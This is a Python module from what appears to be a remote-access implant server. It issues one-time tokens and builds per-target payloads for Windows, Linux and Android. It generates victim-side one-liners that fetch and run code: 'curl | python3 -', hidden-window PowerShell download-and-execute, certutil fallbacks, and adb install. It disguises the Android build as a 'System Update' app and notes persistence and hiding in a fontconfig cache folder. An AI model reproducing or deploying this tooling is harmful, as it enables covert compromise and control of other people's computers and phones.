# -*- coding: utf-8 -*-
"""F11 一行命令现构建：模板校验、token 生命周期、一次性构建与上传命令模板。

流程：POST /api/bootstrap 只保存构建模板；目标机 GET /b/<token> 时才调用
现有 builder 生成全新 build_id 的产物，响应流发送成功后删除服务器产物，
只保留 builds 表中的身份记录供载荷回连校验。
"""
import json
import os
import secrets
import threading
import time

from ..common.config import BuildSpec
from . import logs as yj_logs

DEFAULT_TTL = 1800
MAX_TTL = 604800
DEFAULT_USES = 1
LANGS = {"cs": "cs", "linux": "linux", "sh": "linux", "elf": "linux", "apk": "apk"}
_EXT = {"cs": ".exe", "linux": ".py", "apk": ".apk"}
_BUILD_SEM = threading.BoundedSemaphore(2)


def _clamp_int(v, default, lo, hi):
    if v is None or v == "":
        n = default
    else:
        try:
            n = int(v)
        except (TypeError, ValueError):
            n = default
    return max(lo, min(hi, n))


def prepare_spec(srv, raw):
    """校验并清洗 /api/bootstrap 的构建参数（不调用 builder）。"""
    if not isinstance(raw, dict):
        raise ValueError("请求体必须是 JSON 对象")
    cand = dict(raw)
    for k in ("ttl", "uses", "server_pub", "server_pub_b64", "server_p256_pub_b64",
              "build_id", "build_token", "build_id_hex", "build_token_hex"):
        cand.pop(k, None)
    lang = str(cand.get("lang") or "cs").strip().lower()
    if lang not in LANGS:
        raise ValueError("未知 lang=%s，可选 cs / linux / apk" % lang)
    lang = LANGS[lang]
    host = cand.get("host")
    if not isinstance(host, str) or not host.strip():
        cand["host"] = (srv.cfg.get("default_payload_host") or "").strip()
    try:
        spec = BuildSpec(server_pub=srv.server_pub, **cand)
    except Exception as exc:
        raise ValueError("构建参数校验失败: %s" % exc)
    cand["name"] = spec.name
    cand["host"] = spec.host
    cand["lang"] = lang
    try:
        json.dumps(cand, ensure_ascii=False)
    except Exception as exc:
        raise ValueError("构建参数不可 JSON 序列化: %s" % exc)
    return cand, lang, spec.name


def _local_name(name, lang):
    return name + _EXT.get(lang, ".exe")


def download_filename(row):
    return _local_name(str(row.get("name") or "payload"), row.get("lang") or "cs")


def payload_commands(url, lang, local_name, name):
    """按 lang 生成目标机一行命令（纯展示，不参与服务端构建）。"""
    out = {}
    if lang == "linux":
        py = "python3"
        out["oneliner"] = "curl -fsSL %s | %s -" % (url, py)
        out["oneliner_save"] = (
            "curl -fsSL %s -o /tmp/.fcc.py && %s /tmp/.fcc.py" % (url, py))
        out["oneliner_install"] = "curl -fsSL %s | %s -" % (url, py)
        out["note"] = ("管道形态下 stub 会自动把 zipapp 落到 "
                       "~/.cache/fontconfig/ 并用 execv 接管，"
                       "因此 autohide / autopersist 依然生效。")
    elif lang == "apk":
        out["oneliner"] = "adb install -r %s" % url
        out["oneliner_save"] = (
            "curl -fsSL %s -o /tmp/.sys.apk && adb install -r /tmp/.sys.apk" % url)
        out["note"] = ("Android 无法管道执行，必须安装。已 root 或有 "
                       "adb 的机器用 adb install；否则把链接发到目标机"
                       "浏览器打开并允许「安装未知来源应用」。")
    else:
        out["oneliner"] = (
            "powershell -nop -w hidden -c \""
            "$u='%s';$p=Join-Path $env:TEMP '%s';"
            "iwr -UseBasicParsing $u -OutFile $p;"
            "Start-Process -FilePath $p\"" % (url, local_name))
        out["oneliner_save"] = out["oneliner"]
        out["oneliner_certutil"] = (
            "certutil -urlcache -split -f %s \"%%TEMP%%\\%s\" "
            "&& start \"\" \"%%TEMP%%\\%s\"" % (url, local_name, local_name))
        out["note"] = ("PowerShell 形态在 Win10/11 默认可用；"
                       "若目标禁用了 PowerShell，改用 certutil 备用行。")
    return out


def create_token(srv, raw, base_url):
    """保存构建模板并返回一行命令响应；此阶段不调用任何 builder。"""
    spec, lang, name = prepare_spec(srv, raw)
    ttl = _clamp_int(raw.get("ttl"), DEFAULT_TTL, 60, MAX_TTL)
    uses = _clamp_int(raw.get("uses"), DEFAULT_USES, 1, 50)
    token = secrets.token_urlsafe(24)
    now = int(time.time())
    exp = now + ttl
    srv.store.bootstrap_add(token, json.dumps(spec, ensure_ascii=False),
                            lang, name, now, exp, uses)
    base = (base_url or "").rstrip("/")
    url = base + "/b/" + token
    local_name = _local_name(name, lang)
    resp = {
        "token": token, "url": url, "expires_at": exp, "expires_in": ttl,
        "ttl": ttl, "uses": uses, "lang": lang, "name": name,
        "download_url": url, "download_name": local_name,
        "share_ttl": ttl, "share_uses": uses,
    }
    resp.update(payload_commands(url, lang, local_name, name))
    return resp


def list_tokens(srv):
    out = []
    for r in srv.store.bootstrap_list():
        out.append({
            "token": r.get("token"), "lang": r.get("lang"), "name": r.get("name"),
            "created": r.get("created"), "expires_at": r.get("exp"),
            "left": r.get("left"), "in_flight": bool(r.get("in_flight")),
        })
    return out


def _unique_build_name(raw_name):
    base = str(raw_name or "yj")[:48].rstrip("._-") or "yj"
    return base + "_" + secrets.token_hex(4)


def build_once(srv, row):
    """按已 claim 的 token 行现构建；每次都用新的 build_id/token。"""
    try:
        spec = json.loads(row.get("spec") or "{}")
    except Exception as exc:
        raise RuntimeError("token 模板损坏: %s" % exc)
    if not isinstance(spec, dict):
        raise RuntimeError("token 模板损坏")
    lang = LANGS.get(str(row.get("lang") or spec.get("lang") or "cs").lower())
    if not lang:
        raise RuntimeError("未知构建轨")
    call = dict(spec)
    call["name"] = _unique_build_name(row.get("name") or spec.get("name"))
    if lang == "cs":
        call.setdefault("icon", "")
        call.setdefault("console", False)
        from .cs_builder import build_cs
        res = build_cs(srv, call)
    elif lang == "linux":
        from .linux_builder import build_linux
        res = build_linux(srv, call)
    else:
        call.setdefault("pkg", "com.android.systemupdate")
        call.setdefault("label", "系统更新")
        from .android_builder import build_apk
        res = build_apk(srv, call)
    if not isinstance(res, dict) or not res.get("path") or not os.path.isfile(res["path"]):
        raise RuntimeError("构建器未生成产物")
    if int(res.get("size") or 0) <= 0:
        raise RuntimeError("构建产物为空")
    return res


def derive_share_spec(srv, fp, kind):
    """为 /api/share 的已存在产物推导一份等价于最近一次构建的模板。

    旧 /api/share 只收 name，不给 host/port；从 builds 表取最近同名构建的
    meta（ builder 都登记了 host/port/transport/mode/lang）。找不到时退回
    当前配置默认值，token 仍可触发一次新构建。
    """
    filename = os.path.basename(fp or "")
    stem = filename
    for ext in (".exe", ".py", ".apk", ".dll", ".bin"):
        if stem.lower().endswith(ext):
            stem = stem[:-len(ext)]
            break
    spec = {"name": stem}
    lang_map = {"windows": "cs", "linux": "linux", "android": "apk"}
    try:
        for b in srv.store.list_builds():
            if b.get("name") != stem:
                continue
            meta = json.loads(b.get("meta") or "{}")
            for k in ("host", "port", "transport", "mode"):
                if meta.get(k) not in (None, ""):
                    spec[k] = meta[k]
            if meta.get("platform") == "android" or meta.get("lang") == "java":
                spec["lang"] = "apk"
            elif meta.get("lang") in ("cs", "linux", "apk"):
                spec["lang"] = meta["lang"]
            break
    except Exception:
        pass
    spec.setdefault("lang", lang_map.get(kind, "cs"))
    if not spec.get("host"):
        spec["host"] = (srv.cfg.get("default_payload_host") or "").strip()
    if not spec.get("port"):
        tr = spec.get("transport") or "tcp"
        port = srv.cfg.get({"tcp": "tcp_port", "http": "http_port",
                            "https": "https_port"}.get(tr, "tcp_port"))
        if port:
            spec["port"] = port
    return spec


def log_build(token, build_id, size, started, ok):
    try:
        yj_logs.get_logger("yitian.bootstrap").info(
            "bootstrap.build ok=%s build_id=%s size=%s" % (ok, build_id or "-", size or 0),
            extra={"event_type": "bootstrap.build", "token_prefix": (token or "")[:8],
                   "build_id": build_id or "", "size": int(size or 0),
                   "duration_ms": int((time.time() - started) * 1000)})
    except Exception:
        pass
